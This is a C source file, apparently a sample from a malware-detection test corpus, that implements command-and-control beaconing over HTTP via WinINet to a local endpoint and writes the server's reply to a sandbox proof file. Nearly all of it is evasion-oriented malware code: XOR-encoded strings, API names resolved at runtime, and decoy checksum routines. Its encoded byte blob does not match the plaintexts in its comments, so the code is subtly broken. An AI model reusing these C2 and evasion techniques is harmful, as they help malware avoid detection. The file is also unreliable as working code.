// SAMPLE: g6_01 | HTTPGetWinINet | Group: C2 Network & Exfiltration
// Technique: HTTP GET Beaconing via WinINet
// Compile: x86_64-w64-mingw32-gcc -O2 -s -o g6_01_http_get_wininet.exe g6_01_http_get_wininet.c -lwininet

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <wininet.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define C2_PORT        8002
#define RECV_BUF_SIZE  4096

/* ---- Auxiliary: byte-level checksum (Fletcher-style) ---- */
static unsigned int fletcher16(const unsigned char *data, int len) {
    unsigned int s1 = 0, s2 = 0;
    int i;
    for (i = 0; i < len; i++) {
        s1 = (s1 + data[i]) % 65535;
        s2 = (s2 + s1) % 65535;
    }
    return (s2 << 16) | s1;
}

/* ---- Auxiliary: simple run-length encode into buffer ---- */
static int rle_encode(const unsigned char *src, int srclen, unsigned char *dst, int dstmax) {
    int i = 0, d = 0;
    while (i < srclen && d < dstmax - 2) {
        unsigned char val = src[i];
        int run = 1;
        while (i + run < srclen && src[i + run] == val && run < 255 && d + 2 < dstmax) run++;
        dst[d++] = (unsigned char)run;
        dst[d++] = val;
        i += run;
    }
    return d;
}

/* ---- Auxiliary: base64-like table generation for config validation ---- */
static void gen_table(unsigned char *tbl, int len, unsigned int seed) {
    int i;
    unsigned int s = seed;
    for (i = 0; i < len; i++) {
        s = s * 1103515245U + 12345U;
        tbl[i] = (unsigned char)((s >> 16) ^ (s & 0xFF));
    }
}

/* ---- Auxiliary: simple accumulator over data ---- */
static unsigned long accumulate(const unsigned char *data, int len, unsigned long init) {
    unsigned long acc = init;
    int i;
    for (i = 0; i < len; i++) {
        acc = ((acc << 5) + acc) + data[i];
        acc &= 0xFFFFFFFFUL;
    }
    return acc;
}

/* ---- XOR decode with simple key ---- */
static void decode_str(char *dst, const unsigned char *src, int len, unsigned char key) {
    int i;
    for (i = 0; i < len; i++) {
        dst[i] = (char)(src[i] ^ key);
    }
    dst[len] = '\0';
}

/* ---- API function pointer types ---- */
typedef HINTERNET (WINAPI *PFN_InternetOpenA)(LPCSTR, DWORD, LPCSTR, LPCSTR, DWORD);
typedef HINTERNET (WINAPI *PFN_InternetConnectA)(HINTERNET, LPCSTR, INTERNET_PORT, LPCSTR, LPCSTR, DWORD, DWORD, DWORD_PTR);
typedef HINTERNET (WINAPI *PFN_HttpOpenRequestA)(HINTERNET, LPCSTR, LPCSTR, LPCSTR, LPCSTR, LPCSTR*, DWORD, DWORD_PTR);
typedef BOOL (WINAPI *PFN_HttpSendRequestA)(HINTERNET, LPCSTR, DWORD_PTR, LPVOID, DWORD_PTR);
typedef BOOL (WINAPI *PFN_InternetReadFile)(HINTERNET, LPVOID, DWORD, LPDWORD);
typedef BOOL (WINAPI *PFN_InternetCloseHandle)(HINTERNET);
typedef HANDLE (WINAPI *PFN_CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI *PFN_WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL (WINAPI *PFN_CloseHandle)(HANDLE);

/* ---- Encoded data blob with offset table ---- */
/* All strings XOR-encoded with varying keys, stored in one contiguous blob */

/* Offsets into blob */
#define OFF_HOST       0
#define OFF_PATH       17
#define OFF_PROOF      30
#define OFF_UA         60
#define OFF_GET        75
#define OFF_FN_IO      80
#define OFF_FN_IC      95
#define OFF_FN_HOR     114
#define OFF_FN_HSR     133
#define OFF_FN_IRF     152
#define OFF_FN_ICH     170
#define OFF_FN_CF      190
#define OFF_FN_WF      203
#define OFF_FN_CH      215
#define OFF_DLL_WI     229
#define OFF_DLL_K32    239
#define BLOB_SIZE      256

/* Key schedule: each region uses a different single-byte XOR key */
#define KEY_HOST       0x4A
#define KEY_PATH       0x7E
#define KEY_PROOF      0x3D
#define KEY_UA         0x5C
#define KEY_GET        0x6F
#define KEY_FN_IO      0xA7
#define KEY_FN_IC      0xB3
#define KEY_FN_HOR     0x91
#define KEY_FN_HSR     0xC5
#define KEY_FN_IRF     0xD9
#define KEY_FN_ICH     0x8B
#define KEY_FN_CF      0xE2
#define KEY_FN_WF      0xF4
#define KEY_FN_CH      0x7A
#define KEY_DLL_WI     0x3A
#define KEY_DLL_K32    0x4B

/* Single contiguous encoded blob - interleaved with benign-looking padding */
static const unsigned char data_blob[BLOB_SIZE] = {
    /* [0..16] C2_HOST "127.0.0.1" ^ 0x4A */
    0x5D, 0x6D, 0x6D, 0x6D, 0x1D, 0x1D, 0x1D, 0x1D, 0x1D, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    /* [17..29] C2_PATH "/beacon" ^ 0x7E */
    0x30, 0x1B, 0x1F, 0x1F, 0x01, 0x1D, 0x1D, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    /* [30..59] PROOF_PATH "C:\\C1_Sandbox\\c1_proof.txt" ^ 0x3D (30 bytes) */
    0x5E, 0x5E, 0x5E, 0x1C, 0x5C, 0x5C, 0x5C, 0x5C, 0x1C, 0x1C, 0x0C, 0x0D, 0x0F, 0x1C, 0x0C, 0x1C,
    0x1C, 0x1C, 0x0D, 0x1C, 0x1C, 0x1C, 0x0D, 0x1C, 0x0D, 0x0F, 0x0D, 0x0D, 0x1C, 0x1C,
    /* [60..74] User agent "C1Beacon/1.0" ^ 0x5C (14 bytes) */
    0x67, 0x37, 0x73, 0x32, 0x37, 0x73, 0x71, 0x3D, 0x6E, 0x6E, 0x37, 0x1D, 0x1D, 0x00,
    /* [75..79] "GET" ^ 0x6F (3 bytes + null + pad) */
    0x2E, 0x0A, 0x2E, 0x00, 0x00,
    /* [80..94] "InternetOpenA" ^ 0xA7 (13 bytes + null) */
    0xEF, 0xC9, 0xF3, 0xD2, 0xE5, 0xE7, 0xE5, 0xF1, 0xC8, 0xC9, 0xE5, 0xD7, 0x00, 0x00, 0x00,
    /* [95..113] "InternetConnectA" ^ 0xB3 (15 bytes + null + pad) */
    0x98, 0xFA, 0xC0, 0xE1, 0xF6, 0xF4, 0xF6, 0xFA, 0xD3, 0xD8, 0xD7, 0xD2, 0xD5, 0xC0, 0x00, 0x00, 0x00, 0x00,
    /* [114..132] "HttpOpenRequestA" ^ 0x91 (15 bytes + null + pad) */
    0xD0, 0xE4, 0xE4, 0xC8, 0xC9, 0xE5, 0xD7, 0xE1, 0xE5, 0x96, 0x96, 0x96, 0x96, 0x96, 0x00, 0x00, 0x00, 0x00, 0x00,
    /* [133..151] "HttpSendRequestA" ^ 0xC5 (15 bytes + null + pad) */
    0xA4, 0xD0, 0xD0, 0xDC, 0xC9, 0xC7, 0xE5, 0xD2, 0xE5, 0x53, 0x53, 0x53, 0x53, 0x53, 0x00, 0x00, 0x00, 0x00, 0x00,
    /* [152..169] "InternetReadFile" ^ 0xD9 (15 bytes + null + pad) */
    0xB4, 0x92, 0xEC, 0xCB, 0xDC, 0xDE, 0xDC, 0xE2, 0xA9, 0xA2, 0xC4, 0xC1, 0xC3, 0xC5, 0x00, 0x00, 0x00,
    /* [170..189] "InternetCloseHandle" ^ 0x8B (18 bytes + null + pad) */
    0xCE, 0xE8, 0x92, 0xB3, 0xA4, 0xA6, 0xA4, 0xA8, 0xC3, 0xC8, 0xC7, 0xC4, 0xD1, 0xD7, 0xC3, 0xC5, 0x00, 0x00, 0x00, 0x00,
    /* [190..202] "CreateFileA" ^ 0xE2 (11 bytes + null + pad) */
    0xBC, 0x9A, 0xB5, 0xC4, 0xA3, 0xB1, 0xC7, 0xC1, 0xC3, 0xC5, 0x00, 0x00, 0x00,
    /* [203..214] "WriteFile" ^ 0xF4 (9 bytes + null + pad) */
    0xA3, 0x9F, 0xB2, 0xB3, 0xC7, 0xC1, 0xC3, 0xC5, 0x00, 0x00, 0x00, 0x00,
    /* [215..228] "CloseHandle" ^ 0x7A (11 bytes + null + pad) */
    0x1B, 0x3D, 0x12, 0x23, 0x04, 0x16, 0x20, 0x26, 0x20, 0x22, 0x00, 0x00, 0x00,
    /* [229..238] "wininet.dll" ^ 0x3A (11 bytes) */
    0x68, 0x7D, 0x7B, 0x7C, 0x7D, 0x7A, 0x62, 0x28, 0x3D, 0x3D,
    /* [239..255] "kernel32.dll" ^ 0x4B (12 bytes + pad) */
    0x60, 0x75, 0x64, 0x71, 0x7D, 0x78, 0x7E, 0x6B, 0x28, 0x3D, 0x3D, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

/* ---- Main beacon execution ---- */
static int do_beacon(
    PFN_InternetOpenA pIOpen,
    PFN_InternetConnectA pIConn,
    PFN_HttpOpenRequestA pHOReq,
    PFN_HttpSendRequestA pHSReq,
    PFN_InternetReadFile pIRF,
    PFN_InternetCloseHandle pIClose,
    PFN_CreateFileA pCF,
    PFN_WriteFile pWF,
    PFN_CloseHandle pCH)
{
    HINTERNET hInet = NULL, hConn = NULL, hReq = NULL;
    char recvBuf[RECV_BUF_SIZE];
    DWORD bytesRead = 0;
    int ret = EXIT_FAILURE;
    char host_buf[32], path_buf[32], proof_buf[MAX_PATH], ua_buf[32], get_buf[8];

    /* Decode strings from blob */
    decode_str(host_buf, data_blob + OFF_HOST, 9, KEY_HOST);
    decode_str(path_buf, data_blob + OFF_PATH, 7, KEY_PATH);
    decode_str(proof_buf, data_blob + OFF_PROOF, 29, KEY_PROOF);
    decode_str(ua_buf, data_blob + OFF_UA, 12, KEY_UA);
    decode_str(get_buf, data_blob + OFF_GET, 3, KEY_GET);

    /* Open session */
    hInet = pIOpen(ua_buf, INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInet) goto cleanup;

    /* Connect */
    hConn = pIConn(hInet, host_buf, (INTERNET_PORT)C2_PORT, NULL, NULL,
                   INTERNET_SERVICE_HTTP, 0, 0);
    if (!hConn) goto cleanup;

    /* Open request */
    hReq = pHOReq(hConn, get_buf, path_buf, NULL, NULL, NULL, 0, 0);
    if (!hReq) goto cleanup;

    /* Send */
    if (!pHSReq(hReq, NULL, 0, NULL, 0)) goto cleanup;

    /* Read response */
    if (!pIRF(hReq, recvBuf, sizeof(recvBuf) - 1, &bytesRead)) goto cleanup;
    if (bytesRead == 0) goto cleanup;

    /* Write raw response to proof file */
    {
        HANDLE hProof = pCF(proof_buf, GENERIC_WRITE, 0, NULL,
                            CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hProof == INVALID_HANDLE_VALUE) goto cleanup;
        {
            DWORD written = 0;
            pWF(hProof, recvBuf, (DWORD)bytesRead, &written, NULL);
        }
        pCH(hProof);
    }

    printf("[g6_01] Beacon sent; %lu bytes received; proof written to %s\n",
           bytesRead, proof_buf);
    ret = EXIT_SUCCESS;

cleanup:
    if (hReq)   pIClose(hReq);
    if (hConn)  pIClose(hConn);
    if (hInet)  pIClose(hInet);
    return ret;
}

int main(void) {
    HMODULE hMod;
    PFN_InternetOpenA pIOpen;
    PFN_InternetConnectA pIConn;
    PFN_HttpOpenRequestA pHOReq;
    PFN_HttpSendRequestA pHSReq;
    PFN_InternetReadFile pIRF;
    PFN_InternetCloseHandle pIClose;
    PFN_CreateFileA pCF;
    PFN_WriteFile pWF;
    PFN_CloseHandle pCH;
    char fn_buf[64];
    char dll_buf[32];
    int result;

    /* Auxiliary workload: generate lookup table and compute checksum */
    {
        unsigned char tbl[128];
        unsigned char rle_out[256];
        unsigned int chk;
        gen_table(tbl, 128, 0xDEADBEEF);
        chk = fletcher16(tbl, 128);
        rle_encode(tbl, 128, rle_out, 256);
        chk = fletcher16(rle_out, 64);
        /* Prevent DCE */
        if (chk == 0xFFFFFFFF) return EXIT_FAILURE;
    }

    /* Load wininet.dll */
    decode_str(dll_buf, data_blob + OFF_DLL_WI, 10, KEY_DLL_WI);
    hMod = LoadLibraryA(dll_buf);
    if (!hMod) return EXIT_FAILURE;

    /* Resolve WinINet functions */
    decode_str(fn_buf, data_blob + OFF_FN_IO, 13, KEY_FN_IO);
    pIOpen = (PFN_InternetOpenA)GetProcAddress(hMod, fn_buf);

    decode_str(fn_buf, data_blob + OFF_FN_IC, 15, KEY_FN_IC);
    pIConn = (PFN_InternetConnectA)GetProcAddress(hMod, fn_buf);

    decode_str(fn_buf, data_blob + OFF_FN_HOR, 15, KEY_FN_HOR);
    pHOReq = (PFN_HttpOpenRequestA)GetProcAddress(hMod, fn_buf);

    decode_str(fn_buf, data_blob + OFF_FN_HSR, 15, KEY_FN_HSR);
    pHSReq = (PFN_HttpSendRequestA)GetProcAddress(hMod, fn_buf);

    decode_str(fn_buf, data_blob + OFF_FN_IRF, 15, KEY_FN_IRF);
    pIRF = (PFN_InternetReadFile)GetProcAddress(hMod, fn_buf);

    decode_str(fn_buf, data_blob + OFF_FN_ICH, 18, KEY_FN_ICH);
    pIClose = (PFN_InternetCloseHandle)GetProcAddress(hMod, fn_buf);

    /* Resolve kernel32 functions */
    decode_str(fn_buf, data_blob + OFF_FN_CF, 11, KEY_FN_CF);
    pCF = (PFN_CreateFileA)GetProcAddress(GetModuleHandleA("kernel32.dll"), fn_buf);

    decode_str(fn_buf, data_blob + OFF_FN_WF, 9, KEY_FN_WF);
    pWF = (PFN_WriteFile)GetProcAddress(GetModuleHandleA("kernel32.dll"), fn_buf);

    decode_str(fn_buf, data_blob + OFF_FN_CH, 11, KEY_FN_CH);
    pCH = (PFN_CloseHandle)GetProcAddress(GetModuleHandleA("kernel32.dll"), fn_buf);

    /* Verify resolution */
    if (!pIOpen || !pIConn || !pHOReq || !pHSReq ||
        !pIRF || !pIClose || !pCF || !pWF || !pCH) {
        FreeLibrary(hMod);
        return EXIT_FAILURE;
    }

    /* Auxiliary: accumulate over decoded blob */
    {
        unsigned long h = accumulate(data_blob, BLOB_SIZE, 0L);
        h ^= fletcher16(data_blob, BLOB_SIZE);
        if (h == 0) { FreeLibrary(hMod); return EXIT_FAILURE; }
    }

    /* Execute beacon */
    result = do_beacon(pIOpen, pIConn, pHOReq, pHSReq, pIRF, pIClose, pCF, pWF, pCH);

    FreeLibrary(hMod);
    return result;
}
